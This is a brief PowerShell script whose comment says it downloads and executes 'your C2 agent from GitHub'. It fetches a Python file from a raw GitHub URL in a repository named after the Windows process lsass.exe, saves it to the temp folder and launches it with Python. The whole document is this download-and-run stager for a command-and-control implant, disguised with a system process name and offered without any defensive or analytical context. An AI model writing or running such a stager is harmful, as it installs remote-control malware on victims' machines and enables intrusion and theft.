# downloads and executes your C2 agent from GitHub
$rawUrl = "https://raw.githubusercontent.com/agent3302/lsass.exe/main/lsass.py"
$tempPath = "$env:TEMP\lsass.py"

Invoke-WebRequest -Uri $rawUrl -OutFile $tempPath
Start-Process "python" -ArgumentList $tempPath
